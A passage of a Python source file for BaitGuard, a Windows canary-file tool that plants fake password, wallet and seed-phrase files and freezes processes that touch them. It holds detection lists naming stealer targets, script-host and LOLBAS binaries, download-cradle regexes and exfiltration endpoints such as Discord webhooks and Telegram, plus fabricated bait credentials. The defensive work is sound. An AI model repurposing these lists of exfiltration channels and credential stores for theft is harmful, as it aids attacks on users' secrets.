"""BaitGuard - places bait files (fake passwords/wallets) and freezes
every program that touches one of them. Normal programs never open these files.

How it works: Windows auditing (event 4663) reports every access to the
baits. BaitGuard subscribes to these events live and suspends the process.

Covered attack paths:
  - Read / copy / upload                   -> read access is reported
  - Move, rename, delete                   -> delete access is reported, bait is placed again
  - Move the bait's folder                 -> delete access on the folder is reported
  - Read after moving, hardlink,           -> file is recognized by its file ID, not only by path
    shadow copy (VSS)
  - Change permissions/owner of the file   -> is reported
  - Turn off auditing, clear the log,      -> event 4719/1102 is reported, self-check every 15 s
    remove bait auditing                      repairs and reports
  - Access while BaitGuard was not running -> reported at startup from the Windows log
Limits: An attacker with admin rights can kill BaitGuard or read the disk raw.
Windows collects events for up to 1 s before delivering them; flush_events() shortens that to a few hundredths.

Start:       python baitguard.py            (asks for admin rights)
Remove:      button "Remove baits" or       python baitguard.py --uninstall
Self-test:   python baitguard.py --selftest (no admin, checks only the logic)
"""
import contextlib
import ctypes
import datetime
import hashlib
import json
import os
import queue
import re
import shutil
import struct
import subprocess
import sys
import threading
import time
import xml.etree.ElementTree as ET


def _harden_environment():
    """System paths from Windows itself (kernel/HKLM) instead of environment variables. User variables live in
    HKCU\\Environment, every program of the user can set them - and the scheduled task starts BaitGuard
    WITH ADMIN RIGHTS and exactly these variables. A redirected %ProgramFiles% would otherwise run a foreign
    MpCmdRun.exe as admin, %ProgramData% would put the settings at the attacker, PSModulePath would load foreign
    PowerShell modules (known UAC bypass as with "SilentCleanup"/%windir%)."""
    import winreg
    k32 = ctypes.windll.kernel32
    buf = ctypes.create_unicode_buffer(260)
    k32.GetSystemWindowsDirectoryW(buf, 260)
    win = buf.value or "C:\\Windows"
    drive = win[:2]

    def hklm(sub, name, default):
        try:
            with winreg.OpenKey(winreg.HKEY_LOCAL_MACHINE, sub, 0, winreg.KEY_READ | winreg.KEY_WOW64_64KEY) as k:
                v = str(winreg.QueryValueEx(k, name)[0])
        except OSError:
            return default
        v = re.sub("%systemdrive%", lambda _: drive, v, flags=re.I)
        return re.sub("%systemroot%", lambda _: win, v, flags=re.I)

    cv, pl = r"SOFTWARE\Microsoft\Windows\CurrentVersion", r"SOFTWARE\Microsoft\Windows NT\CurrentVersion\ProfileList"
    pf = hklm(cv, "ProgramFilesDir", drive + "\\Program Files")
    pf86 = hklm(cv, "ProgramFilesDir (x86)", drive + "\\Program Files (x86)")
    pd = hklm(pl, "ProgramData", drive + "\\ProgramData")
    s32 = os.path.join(win, "System32")
    psm = os.path.join(s32, "WindowsPowerShell", "v1.0", "Modules")
    for k, v in {"SystemRoot": win, "windir": win, "SystemDrive": drive, "ProgramFiles": pf, "ProgramW6432": pf,
                 "ProgramFiles(x86)": pf86, "CommonProgramFiles": hklm(cv, "CommonFilesDir", pf + "\\Common Files"),
                 "CommonProgramW6432": hklm(cv, "CommonFilesDir", pf + "\\Common Files"),
                 "CommonProgramFiles(x86)": hklm(cv, "CommonFilesDir (x86)", pf86 + "\\Common Files"),
                 "ProgramData": pd, "ALLUSERSPROFILE": pd, "ComSpec": os.path.join(s32, "cmd.exe"),
                 "PSModulePath": os.path.join(pf, "WindowsPowerShell", "Modules") + ";" + psm}.items():
        os.environ[k] = v
    # Windows folder first: netsh/schtasks & co. must not come from a user folder
    first = [s32, win, os.path.join(s32, "Wbem"), os.path.join(s32, "WindowsPowerShell", "v1.0")]
    rest = [p for p in os.environ.get("PATH", "").split(";") if p and os.path.normcase(p) not in map(os.path.normcase, first)]
    os.environ["PATH"] = ";".join(first + rest)
    # user variables that make this admin process (or its children) load foreign code or trust a foreign server:
    # .NET profilers/startup hooks (pythonnet, PowerShell), Python paths, proxies and CA files (update download),
    # WebView2 browser folder/arguments (e.g. a remote debugging port)
    bad = ("COR_", "CORECLR_", "COMPLUS_", "DOTNET_", "PYTHON", "SSL_CERT", "REQUESTS_CA", "CURL_CA", "WEBVIEW2_",
           "PSEXECUTIONPOLICY")
    for k in list(os.environ):
        if k.upper().startswith(bad) or k.upper().endswith("_PROXY"):
            del os.environ[k]
    # User folder from the logon token (HKLM ProfileList), not from %USERPROFILE%
    k32.GetCurrentProcess.restype = ctypes.c_void_p
    tok, size, pb = ctypes.c_void_p(), ctypes.c_ulong(1024), ctypes.create_unicode_buffer(1024)
    if not ctypes.windll.advapi32.OpenProcessToken(ctypes.c_void_p(k32.GetCurrentProcess()), 0x0008, ctypes.byref(tok)):
        return
    try:
        if not ctypes.windll.userenv.GetUserProfileDirectoryW(tok, pb, ctypes.byref(size)) or not pb.value:
            return
    finally:
        k32.CloseHandle(tok)
    prof = pb.value
    inside = lambda p: os.path.normcase(os.path.abspath(p or "")).startswith(os.path.normcase(prof) + "\\")
    os.environ["USERPROFILE"] = prof
    for k, sub in (("APPDATA", "AppData\\Roaming"), ("LOCALAPPDATA", "AppData\\Local"),
                   ("TEMP", "AppData\\Local\\Temp"), ("TMP", "AppData\\Local\\Temp")):
        if not inside(os.environ.get(k)):  # otherwise BaitGuard (admin) places baits/profiles e.g. in C:\Windows
            os.environ[k] = os.path.join(prof, sub)


if os.name == "nt":
    _harden_environment()
SYSTEM32 = os.path.join(os.environ.get("SystemRoot", "C:\\Windows"), "System32")


def sysexe(name):
    """Windows program always with full path: never a file of the same name from the current folder."""
    return os.path.join(SYSTEM32, name)


POWERSHELL = os.path.join(SYSTEM32, "WindowsPowerShell", "v1.0", "powershell.exe")


def powershell(script, modules, **kw):
    """Admin PowerShell only with Windows' own modules, loaded by fixed path. Auto-loading is off:
    otherwise a module from Documents\\WindowsPowerShell\\Modules (writable by every program) would win."""
    mdir = os.path.join(SYSTEM32, "WindowsPowerShell", "v1.0", "Modules")
    pre = "$PSModuleAutoLoadingPreference='None';" + "".join(
        f"Import-Module '{os.path.join(mdir, m)}' -ErrorAction Stop;" for m in modules)
    return subprocess.run([POWERSHELL, "-NoProfile", "-NonInteractive", "-Command", pre + script], **kw)


# Program and data live where only admins may write. Otherwise malware without
# admin rights could replace the program that runs with admin rights at startup.
def install_dir(value=None):
    """Install folder: selectable in setup, stored in HKLM (only admins write there); setup locks it
    down. Only a folder named BaitGuard on a drive counts, never a drive root or a network path:
    uninstall deletes this folder."""
    default = os.path.join(os.environ.get("ProgramFiles", "C:\\Program Files"), "BaitGuard")
    if value is None:
        try:
            import winreg
            with winreg.OpenKey(winreg.HKEY_LOCAL_MACHINE, "Software\\BaitGuard", 0,
                                winreg.KEY_READ | winreg.KEY_WOW64_64KEY) as k:
                value = winreg.QueryValueEx(k, "InstallDir")[0]
        except OSError:
            return default
    d = os.path.normpath(str(value))
    drive, rest = os.path.splitdrive(d)
    if len(drive) != 2 or not rest.startswith("\\") or os.path.basename(d).lower() != "baitguard":
        return default
    return d


PROGRAM_DIR = install_dir()
APP_DIR = os.path.join(os.environ.get("ProgramData", "C:\\ProgramData"), "BaitGuard")
# WebView2 profile of the windows. In the user profile on purpose: WebView2 runs its processes as the plain user
# (measured: every profile file is owned by the user). In the admin-only data folder they could not write and the
# window never loaded (dashboard ready only after ~52 s, since 1.0.7). A user-writable profile gives malware nothing
# new; the only admin access is pywebview's rmtree on close, which does not follow junctions (Python >= 3.8).
WEBVIEW_DIR = os.path.join(os.environ.get("LOCALAPPDATA", "."), "BaitGuardUI", "webview")
OLD_APP_DIR = os.path.join(os.environ.get("LOCALAPPDATA", "."), "BaitGuard")
# Any user process can set these in HKCU\Environment: WEBVIEW2_ADDITIONAL_BROWSER_ARGUMENTS opens a DevTools port into
# the admin window's API (proven), WEBVIEW2_BROWSER_EXECUTABLE_FOLDER loads a foreign runtime DLL into this admin process.
for _k in [k for k in os.environ if k.upper().startswith("WEBVIEW2_")]:
    del os.environ[_k]
STATE = os.path.join(APP_DIR, "baits.json")
LAST_SEEN = os.path.join(APP_DIR, "last_seen.txt")
AUDIT_BEFORE = os.path.join(APP_DIR, "audit_before.json")  # audit policy before BaitGuard (restored on uninstall)
LOG = os.path.join(APP_DIR, "events.log")
CLEAN_EXIT = os.path.join(APP_DIR, "clean_exit")
CLEAN_REASONS = ("quit", "shutdown", "update", "setup", "uninstall")


def mark_clean_exit(reason):
    with open(CLEAN_EXIT, "w") as f:
        f.write(reason)


_SETUP_SEEN = None  # time.monotonic() when the self-check first saw the current setup marker


def setup_announced():
    """Setup/update/uninstall announced itself (clean_exit) and stops the watch service on purpose: the self-check
    neither repairs nor alarms for 30 s (setup ends BaitGuard within ~15 s; still running later = setup was aborted). An older marker - or one dated in the future - was forged by an admin. The
    30 s count from when the marker was first seen, so re-touching it does not extend the pause; only a marker that
    was gone in between starts a new one."""
    global _SETUP_SEEN
    try:
        valid = clean_exit_marked() and 0 <= time.time() - os.path.getmtime(CLEAN_EXIT) < 30
    except OSError:
        valid = False
    if not valid:
        _SETUP_SEEN = None
        return False
    if _SETUP_SEEN is None:
        _SETUP_SEEN = time.monotonic()  # not the wall clock: setting the clock back must not stretch the pause
    return time.monotonic() - _SETUP_SEEN < 30


def clean_exit_marked():
    """A real exit/setup writes its reason. An empty or unknown marker was forged (e.g. an admin wrote it and then killed
    BaitGuard together with the watch service, whose restarted copy no longer knows the exit code)."""
    try:
        with open(CLEAN_EXIT) as f:
            return f.read().strip() in CLEAN_REASONS
    except OSError:
        return False


def setup_died():
    """Setup/update announced itself but never finished: the marker is from before the last boot (power cut) or older
    than 10 min. The next BaitGuard start removes the marker, so it only survives if that start never came."""
    import psutil
    try:
        with open(CLEAN_EXIT) as f:
            if f.read().strip() not in ("setup", "update"):
                return False
        made = os.path.getmtime(CLEAN_EXIT)
    except OSError:
        return False
    return made < psutil.boot_time() or time.time() - made > 600


UPDATER_MARK = os.path.join(APP_DIR, "updater_pid")
HEARTBEAT = os.path.join(APP_DIR, "heartbeat")  # running instance ticks here; the per-minute task replaces a suspended one
LAST_BEAT_BEFORE_START = None  # last tick of the previous instance (time of an unexpected end)
HEARTBEAT_STALE = 90  # seconds without tick -> instance counts as hung/suspended


def beat():
    try:
        os.utime(HEARTBEAT, None) if os.path.exists(HEARTBEAT) else open(HEARTBEAT, "w").close()
    except OSError:
        pass


def heartbeat_fresh():
    """Is the running instance still ticking? A suspended process no longer ticks."""
    try:
        return time.time() - os.path.getmtime(HEARTBEAT) < HEARTBEAT_STALE
    except OSError:
        return False


def heartbeat_loop():
    while not STOPPING.is_set():
        beat()
        STOPPING.wait(20)


def mark_updater():
    """The updater (admin) registers itself: PID, path, time. Several updates in a row all stay valid (replay!)."""
    keep = []
    try:
        with open(UPDATER_MARK) as f:
            keep = [l for l in f.read().splitlines() if l.count("|") == 2 and time.time() - float(l.rsplit("|", 1)[1]) < 86400]
    except (OSError, ValueError):
        pass
    keep.append(f"{os.getpid()}|{os.path.normcase(sys.executable)}|{time.time():.0f}")
    with open(UPDATER_MARK, "w") as f:
        f.write(chr(10).join(keep[-20:]))


def is_updater(pid, path):
    """True if an updater with exactly this PID AND this path was registered in the last 24 h (folder writable by admins only)."""
    try:
        with open(UPDATER_MARK) as f:
            for l in f.read().splitlines():
                p, exe, t = l.split("|")
                if p == str(pid) and exe == os.path.normcase(path) and time.time() - float(t) < 86400:
                    return True
    except (OSError, ValueError):
        pass
    return False
RETIRED = os.path.join(APP_DIR, "retired.json")  # baits whose folder a real program has taken over
GUARD_LOCK = threading.Lock()
SYSMON_CHANNEL = "Microsoft-Windows-Sysmon/Operational"
DEFENDER_CHANNEL = "Microsoft-Windows-Windows Defender/Operational"
DEFENDER_PROVIDER = "Microsoft-Windows-Windows Defender"
OWN_EXE = os.path.join(PROGRAM_DIR, "BaitGuard.exe").lower()
MPCMDRUN = os.path.join(os.environ.get("ProgramFiles", "C:\\Program Files"), "Windows Defender", "MpCmdRun.exe")
OWN_AUDIT_CHANGES = []  # UTC times at which BaitGuard itself set auditpol (-> no 4719 alarm)
# Process rights that allow killing, suspending or injecting code into BaitGuard
PROC_TERMINATE, PROC_CREATE_THREAD, PROC_VM_WRITE, PROC_SUSPEND_RESUME = 0x1, 0x2, 0x20, 0x800
DANGEROUS_PROC_ACCESS = PROC_TERMINATE | PROC_CREATE_THREAD | PROC_VM_WRITE | PROC_SUSPEND_RESUME
FROZEN = {}  # pid -> start time; processes frozen by us
FROZEN_THREADS = {}  # pid -> thread IDs at freeze time
DROPPERS = {}  # pid -> [pid, ...] co-frozen launcher programs (go along with "Resume"/"Kill")
STOPPING = threading.Event()
# Audit subcategory "File System" by GUID, because the name differs on German Windows.
FILE_SYSTEM_AUDIT = "{0CCE921D-69AE-11D9-BED3-505054503030}"
NS = {"e": "http://schemas.microsoft.com/win/2004/08/events/event"}

READ_DATA, WRITE_DATA, APPEND_DATA = 0x1, 0x2, 0x4
DELETE, WRITE_DAC, WRITE_OWNER = 0x10000, 0x40000, 0x80000
FILE_AUDIT = READ_DATA | WRITE_DATA | APPEND_DATA | DELETE | WRITE_DAC | WRITE_OWNER
DELETE_CHILD = 0x40
DIR_AUDIT = DELETE | DELETE_CHILD | WRITE_DAC | WRITE_OWNER  # no listing: Explorer does that constantly
CHECK_SECONDS = 15

# Windows' own readers (Defender scan, search indexer). Trusted only if they also live in the system folder,
# otherwise malware could simply call itself "msmpeng.exe".
SYSTEM_DIRS = {"c:\\windows", "c:\\windows\\system32", "c:\\windows\\syswow64",  # only admins write here
               "c:\\windows\\system32\\wbem"}  # WmiPrvSE reads disk info for hardware tools
DEFENDER_DIRS = ("c:\\programdata\\microsoft\\windows defender\\platform\\",
                 "c:\\program files\\windows defender\\")
# Installed programs and Windows apps (SearchHost, Widgets): only admins/TrustedInstaller write there
ADMIN_PREFIXES = ("c:\\program files\\", "c:\\program files (x86)\\", "c:\\windows\\systemapps\\")
WIN_PREFIX = "c:\\windows\\"  # only TrustedInstaller writes to SystemApps: the location is enough there
# Signed programs that read their own password/cookie store; any other signed one = warning
STORE_OWNERS = {"Chrome": {"chrome.exe"}, "Edge": {"msedge.exe"}, "Brave": {"brave.exe"},
                "Discord": {"discord.exe"}, "Telegram": {"telegram.exe"}, "Steam": {"steam.exe"}, "Firefox": {"firefox.exe"},
                "Roblox": {"robloxplayerbeta.exe", "robloxstudiobeta.exe", "robloxplayerlauncher.exe",
                           "robloxcrashhandler.exe"},
                "Minecraft": {"minecraft.exe", "minecraftlauncher.exe"}}
TRUSTED_NAMES = {"msmpeng.exe", "mpdefendercoreservice.exe", "nissrv.exe", "mssense.exe",
                 "searchindexer.exe", "searchprotocolhost.exe", "searchfilterhost.exe"}
# Freezing these processes would cripple Windows: only warn.
NEVER_FREEZE = {"explorer.exe", "csrss.exe", "lsass.exe", "services.exe", "smss.exe",
                "wininit.exe", "winlogon.exe", "svchost.exe", "dwm.exe"}
# Signed, but run arbitrary foreign code (scripts): signature means nothing -> freeze anyway.
SCRIPT_HOSTS = {"powershell.exe", "pwsh.exe", "powershell_ise.exe", "cmd.exe", "wscript.exe", "cscript.exe",
                "mshta.exe", "rundll32.exe", "regsvr32.exe", "msbuild.exe", "installutil.exe", "regasm.exe",
                "regsvcs.exe", "wmic.exe", "certutil.exe", "bitsadmin.exe", "curl.exe", "conhost.exe",
                "python.exe", "pythonw.exe", "py.exe", "pyw.exe", "node.exe", "java.exe", "javaw.exe",
                "autohotkey.exe", "autohotkey64.exe", "autoit3.exe", "autoit3_x64.exe", "msiexec.exe",
                # other interpreters (Git ships perl/bash in Program Files, unsigned): run any script (G49-1)
                "perl.exe", "wperl.exe", "ruby.exe", "rubyw.exe", "php.exe", "php-cgi.exe", "php-win.exe",
                "lua.exe", "luajit.exe", "tclsh.exe", "tclsh86.exe", "wish.exe", "wish86.exe", "deno.exe",
                "bun.exe", "bash.exe", "sh.exe", "dash.exe", "zsh.exe", "busybox.exe", "rscript.exe", "julia.exe",
                # signed Windows tools abused by attackers (LOLBAS): pack, inject, execute
                "tar.exe", "mavinject.exe", "ttdinject.exe", "tttracer.exe", "scriptrunner.exe",
                "syncappvpublishingserver.exe", "sudo.exe", "wuauclt.exe", "sdbinst.exe", "edit.exe",
                # copy locked browser databases or print files: typical stealer helpers
                "esentutl.exe", "findstr.exe", "xcopy.exe", "forfiles.exe", "expand.exe", "robocopy.exe"}
PS_CHANNEL = "Microsoft-Windows-PowerShell/Operational"
PROGRAM_DIRS = [os.environ.get("ProgramFiles", "C:\\Program Files"),
                os.environ.get("ProgramFiles(x86)", "C:\\Program Files (x86)")]
STORES = os.path.join(APP_DIR, "stores.json")  # real password stores on which BaitGuard has set a SACL
STORE_ERRORS = set()
USER_AUDIT = os.path.join(APP_DIR, "user-dirs.json")  # user folders on which BaitGuard audits rename/delete
FULL_SCAN = {"checked": 0.0, "last": None, "running": False}
SETTINGS_FILE = os.path.join(APP_DIR, "settings.json")  # lives in the locked data folder: only admins change it
DEFAULT_SETTINGS = {"reaction": "freeze", "block_internet": True, "guard_stores": True, "guard_clipboard": True,
                    "guard_autostart": True, "guard_dns": True, "guard_powershell": True, "full_scan": True,
                    "full_scan_days": 30, "log_info": True, "weekly_report": False, "quarantine": True,
                    "guard_ransom": True, "alerts_on_top": True, "language": "auto", "seen_version": ""}
REACTIONS = ("freeze", "kill", "warn")
COMFORT_SETTINGS = ("alerts_on_top", "log_info", "weekly_report")  # switching these off weakens nothing


def weakens(old, new):
    """True if new switches a protection off or only warns instead of acting."""
    return (any(isinstance(v, bool) and k not in COMFORT_SETTINGS and old.get(k) and not new.get(k)
                for k, v in DEFAULT_SETTINGS.items())
            or (new.get("reaction") == "warn" and old.get("reaction") != "warn")
            or new.get("full_scan_days", 0) > old.get("full_scan_days", 0))  # rarer full scans
LANGS = ("auto", "de", "en", "es", "fr", "it", "nl", "pt", "pl", "tr", "ru")  # auto = Windows language
SCAN_DAYS = (7, 14, 30)
SETTINGS = dict(DEFAULT_SETTINGS)
VERSION = "1.1.0"  # must match the git tag (v1.0.0)
BETA = False  # test kits only: alarm windows open behind other apps. Set False before a public release!
GITHUB_REPO = "socialtommy/BaitGuard"  # "owner/BaitGuard" - fill in after upload, otherwise update via the local script
QUARANTINE_DIR = os.path.join(APP_DIR, "quarantine")  # locked data folder: admins only
QUARANTINE = os.path.join(APP_DIR, "quarantine.json")
# Ransomware behavior (Sysmon 11/26): this many hits in this many seconds -> freeze
RANSOM_LIMIT, RANSOM_WINDOW = 15, 20
USER_DIRS = ("\\documents\\", "\\pictures\\", "\\desktop\\", "\\videos\\", "\\music\\",
             "\\dokumente\\", "\\bilder\\")  # OneDrive names its folders in German
DOC_EXT = (".doc", ".docx", ".xls", ".xlsx", ".ppt", ".pptx", ".pdf", ".txt", ".csv", ".rtf", ".odt", ".ods",
           ".jpg", ".jpeg", ".png", ".heic", ".psd", ".mp4", ".mov", ".zip", ".7z", ".rar")
DOWNLOAD_EXT = (".crdownload", ".part", ".partial", ".download", ".tmp")
ALLOWED = os.path.join(APP_DIR, "allowed.json")  # "Always allow": [{"path", "sha256"}], only admins change it
_HASHES = {}  # (path, size, mtime) -> SHA-256
# harmless warnings: Windows notification instead of a window, shield stays green
TOAST_ACTIONS = ("nur gewarnt (verifizierte App)", "nur gewarnt (Systemprozess)")
WEEKLY = os.path.join(APP_DIR, "weekly.txt")  # time of the last weekly report
UI_FILE = os.path.join(getattr(sys, "_MEIPASS", os.path.dirname(os.path.abspath(__file__))), "ui", "dashboard.html")
# "Run" dialog/Explorer starts a script program with download/hidden code = typical ClickFix command
CLICKFIX_HOSTS = {"powershell.exe", "pwsh.exe", "mshta.exe", "cmd.exe", "wscript.exe", "cscript.exe", "rundll32.exe",
                  "msiexec.exe", "curl.exe", "certutil.exe", "bitsadmin.exe", "regsvr32.exe", "conhost.exe"}
CLICKFIX_RE = re.compile(r"\bhttps?:|\s-enc|frombase64string|\biex\b|invoke-expression|downloadstring"
                         r"|\s-w(?:indowstyle)?\s+hidden", re.I)
PS_CRED = ("login data", "local state", "network\\cookies", "leveldb", "telegram desktop", "cryptunprotectdata",
           "protecteddata]::unprotect", "encrypted_key", "wallet.dat", "roblosecurity")
PS_EXFIL = ("api.telegram.org", "discord.com/api/webhooks", "discordapp.com/api/webhooks", "uploadfile", "uploaddata",
            "uploadstring", "invoke-restmethod", "invoke-webrequest", "net.webclient", "pastebin.com", "transfer.sh",
            "gofile.io", "catbox.moe", "webhook.site")
# Games/tools often query their own IP: too weak a signal to freeze, log only
IP_LOOKUP = ("ip-api.com", "ipinfo.io", "api.ipify.org", "icanhazip.com", "ipwho.is")

FAKE_PASSWORDS = """Meine Passwoerter (NICHT LOESCHEN)
=================================
Google:   max.mustermann.privat@gmail.com / Sonne2019!kaffee
Amazon:   max.mustermann.privat@gmail.com / Amz#88412kd
Sparkasse Online-Banking: Anmeldename 4471920833 / PIN 58213
PayPal:   max.mustermann.privat@gmail.com / Pp_Sommer!2024
Binance:  maxm_trades / Bn9!xQ2lw#7
Seed (Ledger Backup): ladder piano orbit fringe usual tackle mercy shadow cliff ozone garlic remind
"""

CUSTOM = os.path.join(APP_DIR, "custom_baits.json")  # user-created baits: [{"path", "kind"}], only admins change it
MAX_CUSTOM = 30
# No images/PDFs/Office: Explorer reads their content for thumbnails and would trigger an alarm.
BAIT_EXT = (".txt", ".csv", ".kdbx", ".dat", ".json", ".key", ".wallet", ".seco", ".ini", ".xml", ".log", ".bak")
_RESERVED = {"CON", "PRN", "AUX", "NUL"} | {f"{p}{i}" for p in ("COM", "LPT") for i in range(1, 10)}


def _hex4():
    return os.urandom(2).hex()


BAIT_KINDS = {  # kind -> (default file name, content)
    "passwords": ("Passwoerter.txt", lambda: FAKE_PASSWORDS.encode("utf-8")),
    "codes": ("2FA-Backup-Codes.txt", lambda: ("Google 2FA Backup-Codes\n" + "\n".join(
        f"{_hex4()} {_hex4()}" for _ in range(10))).encode()),
    "seed": ("wallet-seed.txt", lambda: b"MetaMask Seed - NICHT TEILEN\nmarble tiger elbow crush absent vintage hover "
                                        b"rail exotic gossip lumber spoon"),
    "bank": ("!Kontoauszuege_2025.csv", lambda: ("Datum;Buchungstext;Betrag;Saldo\n" + "\n".join(
        f"{d:02d}.03.2025;Lastschrift {os.urandom(3).hex().upper()};-{int.from_bytes(os.urandom(2), 'big') % 900 + 10},"
        f"{int.from_bytes(os.urandom(1), 'big') % 100:02d};" for d in range(1, 29))).encode("utf-8")),
    "keepass": ("!Passwoerter.kdbx", lambda: b"\x03\xd9\xa2\x9a\x67\xfb\x4b\xb5\x01\x00\x04\x00" + os.urandom(4084)),
    "wallet": ("wallet.dat", lambda: b"\x00\x00\x00\x00\x01\x00\x00\x00" + os.urandom(4088)),
}


def bait_kind(path):
    """Kind of a bait without a program folder (Desktop/Documents/custom), else None."""
    for c in load_json(CUSTOM, []):
        if isinstance(c, dict) and c.get("path") == path and c.get("kind") in BAIT_KINDS:
            return c["kind"]
    name = os.path.basename(path)
    return next((k for k, (n, _) in BAIT_KINDS.items() if n == name), None)


def in_profile(path, profile=None):
    profile = profile or os.environ.get("USERPROFILE", "")
    if not profile:
        return False
    profile = os.path.normcase(os.path.abspath(profile))
    return os.path.normcase(os.path.abspath(path)).startswith(profile + "\\")


def custom_bait_problem(folder, name, kind, count, profile=None):
    """Error code for a new custom bait, "" = ok. Name comes from the window: untrusted."""
    if kind not in BAIT_KINDS or count >= MAX_CUSTOM:
        return "limit" if kind in BAIT_KINDS else "name"
    if (not isinstance(name, str) or not re.fullmatch(r'[^\\/:*?"<>|\x00-\x1f]{1,80}', name)
            or name.endswith((".", " ")) or name.split(".")[0].upper().strip() in _RESERVED
            or not name.lower().endswith(BAIT_EXT)):
        return "name"
    folder = os.path.abspath(folder or "")
    if len(os.path.join(folder, name)) >= 250:  # without "LongPathsEnabled" Windows fails from 260 characters
        return "folder"
    # Only in the user's own folder; OneDrive would sync (= read) the bait -> false alarm
    if not os.path.isdir(folder) or not in_profile(os.path.join(folder, name), profile) or "onedrive" in folder.lower():
        return "folder"
    d = folder
    while in_profile(d, profile):  # a junction in the path could redirect BaitGuard (admin) to C:\Windows
        if is_reparse(d):
            return "link"
        d = os.path.dirname(d)
    if os.path.lexists(os.path.join(folder, name)):
        return "exists"  # never overwrite a real file
    return ""


def custom_baits():
    """Custom baits from the file - every path is checked again (the file could be tampered with):
    only in the user folder, safe extension, no shell special characters."""
    return [c for c in load_json(CUSTOM, []) if isinstance(c, dict) and c.get("kind") in BAIT_KINDS
            and isinstance(c.get("path"), str) and in_profile(c["path"])
            and c["path"].lower().endswith(BAIT_EXT) and not re.search(r'[&|<>^"%\r\n]', c["path"])]


def add_custom_bait(folder, name, kind, replaces=None):
    """replaces: custom bait that is being moved (does not count twice against the limit)."""
    custom = custom_baits()
    count = len(custom) - any(c["path"] == replaces for c in custom)
    err = custom_bait_problem(folder, name, kind, count)
    if not err:
        path = os.path.join(os.path.abspath(folder), name)
        save_json(CUSTOM, custom + [{"path": path, "kind": kind}])
        retired = load_json(RETIRED, [])
        if path in retired:
            save_json(RETIRED, [r for r in retired if r != path])
        log(f"Eigener Koeder angelegt: {path}")
    return err


def delete_bait(path):
    """Remove a bait. Default baits go on the "do not place again" list."""
    state = load_state()
    entry = next((x for x in state if x.get("path") == path), None)
    if not entry:
        return "gone"
    if any(is_reparse(x) for x in bait_chain(path, entry.get("root"))):
        return "link"
    custom = custom_baits()
    rest = [c for c in custom if c["path"] != path]
    if len(rest) != len(custom):
        save_json(CUSTOM, rest)
    else:
        save_json(RETIRED, sorted(set(load_json(RETIRED, [])) | {path}))
    remove_bait(path, entry.get("root"))
    save_state([x for x in state if x.get("path") != path])
    log(f"Koeder vom Benutzer entfernt: {path}")
    return ""


def move_bait(path, folder):
    entry = next((x for x in load_state() if x.get("path") == path), None)
    kind = bait_kind(path) if entry and not entry.get("root") else None
    if not kind:
        return "fixed" if entry else "gone"  # baits in program folders (wallets, browsers) stay where thieves look
    name = os.path.basename(path)
    custom = custom_baits()
    err = custom_bait_problem(folder, name, kind, len(custom) - any(c["path"] == path for c in custom))
    return err or delete_bait(path) or add_custom_bait(folder, name, kind)


LOG_LOCK = threading.Lock()  # own lock, not GUARD_LOCK: log() is called while GUARD_LOCK is held


@contextlib.contextmanager
def log_mutex():
    """Named mutex Global\\BaitGuardLog: the watch service and the main process both append to events.log, a
    thread lock does not reach across processes (B53-1). Recursive per thread, so log_summary -> log() is fine.
    Not openable (other rights) = run without it, the thread lock still holds."""
    k32 = ctypes.WinDLL("kernel32", use_last_error=True)
    k32.CreateMutexW.restype = ctypes.c_void_p
    k32.WaitForSingleObject.argtypes = [ctypes.c_void_p, ctypes.c_uint32]
    k32.ReleaseMutex.argtypes = k32.CloseHandle.argtypes = [ctypes.c_void_p]
    mtx = k32.CreateMutexW(None, False, "Global\\BaitGuardLog")
    owned = bool(mtx) and k32.WaitForSingleObject(mtx, 2000) in (0, 0x80)  # signaled or abandoned
    try:
        yield
    finally:
        if owned:
            k32.ReleaseMutex(mtx)
        if mtx:
            k32.CloseHandle(mtx)


def log(line):
    if not SETTINGS["log_info"] and line.startswith(("Info:", "INFO:")):
        return
    os.makedirs(APP_DIR, exist_ok=True)
    # threads of _act (net block, scan, after kill) write at the same time: unlocked appends lose lines (B53-1)
    with log_mutex(), LOG_LOCK:  # mutex first, like log_summary (holds it, then calls log()): no AB-BA (A54-1)
        try:
            if os.path.getsize(LOG) > 5_000_000:
                os.replace(LOG, LOG + ".1")  # a flood of events must not fill the disk; one older file is kept
        except OSError:
            pass
        with open(LOG, "a", encoding="utf-8") as f:
            f.write(f"{datetime.datetime.now():%Y-%m-%d %H:%M:%S}  {line}\n")


def log_summary(key, line):
    """A periodic summary (the 10-min stats), written once even if two writers fire together: skip it if a
    summary with this key (the line start - counts may differ by a few) was written in the last 15 s. Normal
    spacing is 600 s. The time of the last one per key sits in a small stamp file next to the log, so the
    check does not depend on how much else was logged; check and write run under a named mutex, so two
    processes cannot both pass the check."""
    stamp = os.path.join(os.path.dirname(LOG), "summary-stamp.json")
    with log_mutex():
        try:
            with open(stamp, encoding="utf-8") as f:
                last = json.load(f)
            if not isinstance(last, dict):
                last = {}
        except (OSError, ValueError):
            last = {}
        now = time.time()
        try:
            prev = float(last.get(key) or 0)
        except (TypeError, ValueError):
            prev = 0
        if 0 <= now - prev <= 15:
            return  # written a moment ago
        log(line)
        last[key] = now
        try:
            with open(stamp, "w", encoding="utf-8") as f:
                json.dump(last, f)
        except OSError:
            pass


# ---------------------------------------------------------------- pure logic (testable)

def parse_event(xml_text):
    """Security/Sysmon event XML -> dict(id, provider, object, pid, process, mask, failed, time, data)."""
    root = ET.fromstring(xml_text)
    data = {d.get("Name"): (d.text or "") for d in root.iterfind(".//e:EventData/e:Data", NS)}
    eid = root.find(".//e:System/e:EventID", NS)
    prov = root.find(".//e:System/e:Provider", NS)
    kw = root.find(".//e:System/e:Keywords", NS)
    # Keyword bit "Audit Failure": access was denied (bait is locked)
    failed = kw is not None and bool(int(kw.text or "0", 16) & 0x10000000000000)
    pid_text = data.get("ProcessId") or data.get("SourceProcessId") or ""
    t = root.find(".//e:System/e:TimeCreated", NS)
    when = None
    if t is not None and t.get("SystemTime"):
        stamp = t.get("SystemTime").rstrip("Z")
        if "." in stamp:  # Windows delivers 7 decimal places, Python 3.10 handles max. 6
            head, frac = stamp.split(".")
            stamp = f"{head}.{frac[:6]}"
        when = datetime.datetime.fromisoformat(stamp).replace(tzinfo=datetime.timezone.utc)
    return {"id": int(eid.text) if eid is not None else 0,
            "provider": prov.get("Name", "") if prov is not None else "",
            "object": data.get("ObjectName", ""), "pid": int(pid_text, 0) if pid_text else 0,
            "process": data.get("ProcessName") or data.get("Image") or data.get("SourceImage") or "",
            "mask": int(data.get("AccessMask") or "0", 0), "failed": failed, "time": when, "data": data}


def describe_mask(mask):
    if mask & DELETE:
        return "verschoben/umbenannt/geloescht"
    if mask & (WRITE_DAC | WRITE_OWNER):
